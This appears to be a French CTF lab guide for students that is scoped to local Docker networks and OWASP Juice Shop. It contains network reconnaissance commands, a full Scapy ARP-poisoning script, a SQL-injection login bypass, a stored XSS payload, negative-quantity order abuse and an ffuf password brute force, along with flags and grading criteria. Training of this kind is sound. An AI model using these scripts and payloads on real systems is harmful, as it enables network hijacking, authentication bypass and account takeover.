# CTF — Reconnaissance, ARP poisoning et attaques web

## Périmètre

Ce CTF s'exécute uniquement dans la VM Kali et dans les réseaux Docker du laboratoire.

Adresses autorisées :

- `172.21.0.0/24` : DMZ ;
- `172.22.0.0/24` : LAN ;
- `10.9.0.0/24` : réseau ARP ;
- `127.0.0.1:3001` : OWASP Juice Shop.

Ne lance aucune commande contre une adresse publique, le réseau de l'école ou une machine tierce.

## Architecture requise

La configuration de base doit être complétée par `docker-compose.ctf.yml`.

Cette surcharge :

- rend les réseaux `enum21`, `enum22` et `lan` accessibles depuis Kali ;
- ajoute les hôtes factices `.10`, `.11` et `.14` sur la DMZ ;
- construit `host-m` avec Python, Scapy et la capacité `NET_RAW`.

Depuis la racine du dépôt :

```sh
# 1) Vérifie la configuration fusionnée (optionnel mais recommandé)
docker compose \
  -f docker-compose.yml \
  -f docker-compose.ctf.yml \
  config

# 2) Construit et démarre le labo
docker compose \
  -f docker-compose.yml \
  -f docker-compose.ctf.yml \
  up -d --build

# 3) Affiche l'état des conteneurs (optionnel)
docker compose \
  -f docker-compose.yml \
  -f docker-compose.ctf.yml \
  ps
```

Ce ne sont pas trois lancements du labo :

- `config` valide uniquement la configuration ;
- `up` construit et démarre les conteneurs ;
- `ps` affiche leur état.

Pour démarrer rapidement, seule la commande `up` est nécessaire. `config` est utile pour détecter une erreur avant le démarrage, et `ps` sert à vérifier après.

Si Docker exige `sudo`, ajoute `sudo` devant les commandes `docker compose`.

Le réseau doit rester sur les adresses par défaut du fichier `.env.example`. Si un sous-réseau est déjà utilisé, adapte les trois réseaux et toutes les adresses fixes dans `.env`. Pour la DMZ personnalisée, les trois hôtes factices doivent aussi être adaptés :

```sh
ENUM21_SUBNET=172.23.0.0/24
DMZ_HOST_10_IP=172.23.0.10
DMZ_HOST_11_IP=172.23.0.11
REDIS_IP=172.23.0.13
DMZ_HOST_14_IP=172.23.0.14
```

---

# PHASE 1 — Reconnaissance et énumération réseau

## Objectif

Construire une carte des hôtes et des services de la DMZ et du LAN, puis récupérer le Flag 1 depuis Samba.

## 1a — Découverte des hôtes

Exécute :

```sh
sudo nmap -sn 172.21.0.0/24
sudo nmap -sn 172.22.0.0/24
```

Résultat attendu :

- la passerelle `.1` de chaque réseau est une interface de Kali ;
- les adresses `.10`, `.11`, `.13` et `.14` répondent sur la DMZ ;
- les adresses `.12`, `.13` et `.14` répondent sur le LAN.

La passerelle `.1` n'est pas un serveur ACME. Docker utilise l'interface de Kali comme passerelle pour le bridge. C'est pourquoi Nmap voit `.1`.

## 1b — Scan des ports et services

```sh
nmap -sV 172.21.0.10,11,13,14
nmap -sV 172.22.0.12,13,14
nmap -sV -p6379 172.21.0.13
sudo nmap -sU -sV -p161 172.22.0.14
```

Attendus :

- Redis répond sur `172.21.0.13:6379/TCP` ;
- MySQL répond sur `172.22.0.12:3306/TCP` ;
- Samba répond sur `172.22.0.13:445/TCP` ;
- SNMP répond sur `172.22.0.14:161/UDP`.

Ne déduis pas qu'un hôte est sans service uniquement parce que le scan ne trouve aucun port. Le scan `-sV` teste une sélection de ports et ne teste pas tous les ports UDP.

## 1c — Énumération Samba

Liste les partages en invité :

```sh
smbclient -L //172.22.0.13 -U '%' -N
```

Télécharge le fichier public :

```sh
smbclient //172.22.0.13/public -U '%' -N -c 'ls; get policy.txt -'
```

Le fichier contient :

```text
Flag: CTF{public_share_policy_demo}
```

## Validation du Flag 1

Le Flag 1 est accepté uniquement si l'étudiant fournit :

1. la sortie complète de `smbclient` ;
2. le contenu de `policy.txt` ;
3. la chaîne exacte :

```text
CTF{public_share_policy_demo}
```

---

# PHASE 2 — Task 1 : empoisonnement du cache ARP

## Objectif

Utiliser uniquement la Task 1 du labo SEED pour faire croire à Host A que Host B est derrière la MAC de Host M.

Ne fais pas la Task 2, la Task 3, ni aucune interception ou modification de trafic.

## 2a — Vérifier les adresses

Récupère la MAC de Host M :

```sh
docker compose \
  -f docker-compose.yml \
  -f docker-compose.ctf.yml \
  exec host-m sh -c 'cat /sys/class/net/eth0/address'
```

Affiche la table ARP de Host A avant l'attaque :

```sh
docker compose \
  -f docker-compose.yml \
  -f docker-compose.ctf.yml \
  exec host-a arp -n
```

## 2b — Lancer la réponse ARP forgée

Exécute le script Scapy fourni dans `host-m` :

```sh
docker compose \
  -f docker-compose.yml \
  -f docker-compose.ctf.yml \
  exec host-m python3 /app/arp_poison.py \
  --interface eth0 \
  --target-ip 10.9.0.5 \
  --spoof-ip 10.9.0.6 \
  --count 5
```

Script complet :

```python
#!/usr/bin/env python3

import argparse

from scapy.all import ARP, Ether, get_if_hwaddr, sendp, srp


def discover_mac(interface: str, target_ip: str) -> str:
    answered, _ = srp(
        Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=target_ip),
        iface=interface,
        timeout=2,
        verbose=False,
    )

    if not answered:
        raise RuntimeError(f"Impossible de découvrir la MAC de {target_ip}")

    return answered[0][1].hwsrc


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Task 1 SEED : empoisonnement ARP sur Host A"
    )
    parser.add_argument("--interface", default="eth0")
    parser.add_argument("--target-ip", default="10.9.0.5")
    parser.add_argument("--spoof-ip", default="10.9.0.6")
    parser.add_argument("--count", type=int, default=5)
    args = parser.parse_args()

    attacker_mac = get_if_hwaddr(args.interface)
    target_mac = discover_mac(args.interface, args.target_ip)

    packet = (
        Ether(src=attacker_mac, dst=target_mac)
        / ARP(
            op=2,
            hwsrc=attacker_mac,
            psrc=args.spoof_ip,
            hwdst=target_mac,
            pdst=args.target_ip,
        )
    )

    sendp(
        packet,
        iface=args.interface,
        count=args.count,
        inter=0.2,
        verbose=True,
    )

    print(f"MAC Host M ({args.interface}) : {attacker_mac}")
    print(f"MAC Host A ({args.target_ip}) : {target_mac}")
    print(
        f"{args.count} réponses ARP envoyées : "
        f"{args.spoof_ip} -> {attacker_mac} pour {args.target_ip}"
    )


if __name__ == "__main__":
    main()
```

## 2c — Validation

Affiche à nouveau la table ARP de Host A :

```sh
docker compose \
  -f docker-compose.yml \
  -f docker-compose.ctf.yml \
  exec host-a arp -n
```

La ligne attendue est de la forme :

```text
10.9.0.6 ether <MAC_DE_HOST_M> C eth0
```

## Validation du Flag 2

Le Flag 2 est accepté uniquement si :

1. la MAC affichée par Host M est identique à la MAC affichée dans la ligne `10.9.0.6` de Host A ;
2. la ligne correspond à `10.9.0.6` ;
3. l'étudiant fournit les sorties avant/après ;
4. l'étudiant explique que `psrc` vaut `10.9.0.6` et que `hwsrc` vaut la MAC de Host M.

Format de remise :

```text
CTF{ARP_10.9.0.6_<MAC_HOST_M>}
```

Exemple :

```text
CTF{ARP_10.9.0.6_02:42:0a:09:00:69}
```

---

# PHASE 3 — OWASP Juice Shop

## Préparation

Ouvre :

```text
http://127.0.0.1:3001
```

Configure Burp Suite pour intercepter le trafic du navigateur.

Dans toutes les requêtes de cette phase :

- conserve les headers de la requête capturée ;
- remplace uniquement le champ demandé ;
- envoie la requête depuis Burp Repeater.

## 3a — SQL injection : connexion administrateur

### Requête normale à capturer

Dans Burp Proxy, connecte-toi normalement avec un compte de test.

Requête attendue :

```http
POST /rest/user/login HTTP/1.1
Host: 127.0.0.1:3001
Content-Type: application/json
Accept: application/json
Origin: http://127.0.0.1:3001
Referer: http://127.0.0.1:3001/

{"email":"test@example.com","password":"Test123!"}
```

### Requête modifiée

Dans Burp Repeater, remplace le corps par :

```http
POST /rest/user/login HTTP/1.1
Host: 127.0.0.1:3001
Content-Type: application/json
Accept: application/json
Origin: http://127.0.0.1:3001
Referer: http://127.0.0.1:3001/

{"email":"admin' --","password":"x"}
```

Payload exact :

```text
admin' --
```

Le serveur construit une requête SQL de la forme :

```sql
WHERE email = 'admin' --' AND password = 'x'
```

Le commentaire SQL `--` neutralise la vérification du mot de passe.

### Validation du Flag 3

La réponse doit être `HTTP 200` avec un jeton d'authentification.

La validation est réussie si :

1. l'étudiant obtient le jeton administrateur ;
2. le tableau de score affiche le challenge `Login Admin` résolu ;
3. l'étudiant fournit la requête Burp modifiée et la réponse `200`.

## 3b — XSS stockée via création de compte

### Requête à capturer

Crée un compte de test et intercepte :

```http
POST /api/Users HTTP/1.1
Host: 127.0.0.1:3001
Content-Type: application/json
Accept: application/json
Origin: http://127.0.0.1:3001
Referer: http://127.0.0.1:3001/

{"email":"test@example.com","password":"Test123!","passwordRepeat":"Test123!","securityQuestion":{"id":1,"question":"Your eldest siblings middle name?","createdAt":"2026-12-11T00:00:00.000Z","updatedAt":"2026-12-11T00:00:00.000Z"},"securityAnswer":"test"}
```

Dans Burp Repeater, remplace uniquement la valeur `email` par le payload exact :

```json
"email":"<iframe src=\"javascript:alert(`xss`)\">"
```

Corps JSON complet attendu :

```json
{"email":"<iframe src=\"javascript:alert(`xss`)\">","password":"Test123!","passwordRepeat":"Test123!","securityQuestion":{"id":1,"question":"Your eldest siblings middle name?","createdAt":"2026-12-11T00:00:00.000Z","updatedAt":"2026-12-11T00:00:00.000Z"},"securityAnswer":"test"}
```

Envoie la requête dans Repeater.

Ensuite :

1. connecte-toi en administrateur avec la requête SQL injection de la phase 3a ;
2. ouvre `http://127.0.0.1:3001/#/administration` ;
3. observe le déclenchement de `alert("xss")`.

### Validation du Flag 4

La validation est réussie si :

1. la requête `POST /api/Users` contient le payload exact ;
2. la réponse est `HTTP 201` ;
3. le navigateur de l'administrateur affiche la boîte `xss` ;
4. le challenge `API-only XSS` ou `Client-side XSS Protection` est résolu dans le tableau de score.

## 3c — Logique métier : quantité négative

Ajoute un produit au panier depuis l'interface.

Dans Burp Proxy, intercepte la requête :

```http
POST /api/BasketItems HTTP/1.1
Host: 127.0.0.1:3001
Content-Type: application/json
Authorization: Bearer <JWT>

{"ProductId":<PRODUCT_ID>,"BasketId":<BASKET_ID>,"quantity":1}
```

Dans Burp Repeater, remplace `quantity` par `-100` :

```http
POST /api/BasketItems HTTP/1.1
Host: 127.0.0.1:3001
Content-Type: application/json
Authorization: Bearer <JWT>

{"ProductId":<PRODUCT_ID>,"BasketId":<BASKET_ID>,"quantity":-100}
```

Le texte `<JWT>`, `<PRODUCT_ID>` et `<BASKET_ID>` doit être remplacé par les valeurs réellement capturées.

Passe ensuite une commande depuis l'interface.

### Validation du Flag 5

La validation est réussie si :

1. la requête contient `"quantity":-100` ;
2. l'API accepte la requête ;
3. le total de la commande est négatif ;
4. le challenge `Payback Time` est résolu dans le tableau de score.

## 3d — Force brute avec ffuf

Si le fichier `rockyou.txt` n'est pas décompressé :

```sh
sudo gunzip -k /usr/share/wordlists/rockyou.txt.gz
```

Exécute exactement :

```sh
ffuf -w /usr/share/wordlists/rockyou.txt \
  -X POST \
  -u http://127.0.0.1:3001/rest/user/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"admin@juice-sh.op","password":"FUZZ"}' \
  -mc 200 \
  -fr 'Invalid email or password'
```

Résultat attendu :

- une réponse `HTTP 200` ;
- le mot de passe trouvé est `admin123` ;
- la réponse contient un jeton d'authentification.

### Validation du Flag 6

La validation est réussie si :

1. `ffuf` affiche une réponse `200` ;
2. le mot de passe trouvé est `admin123` ;
3. l'étudiant se connecte avec `admin@juice-sh.op` ;
4. le tableau de score confirme la résolution du challenge correspondant.

---

# Critères de remise

Pour chaque phase, l'étudiant remet :

1. les commandes exécutées ;
2. les sorties utiles ;
3. les requêtes Burp modifiées ;
4. les réponses HTTP ;
5. les flags ;
6. une explication courte de chaque mécanisme.

Les captures d'écran seules ne suffisent pas. Chaque preuve doit être reliée à une commande ou une requête précise.

## Arrêt du laboratoire

```sh
docker compose \
  -f docker-compose.yml \
  -f docker-compose.ctf.yml \
  down
```

Pour supprimer aussi les données MySQL :

```sh
docker compose \
  -f docker-compose.yml \
  -f docker-compose.ctf.yml \
  down -v
```
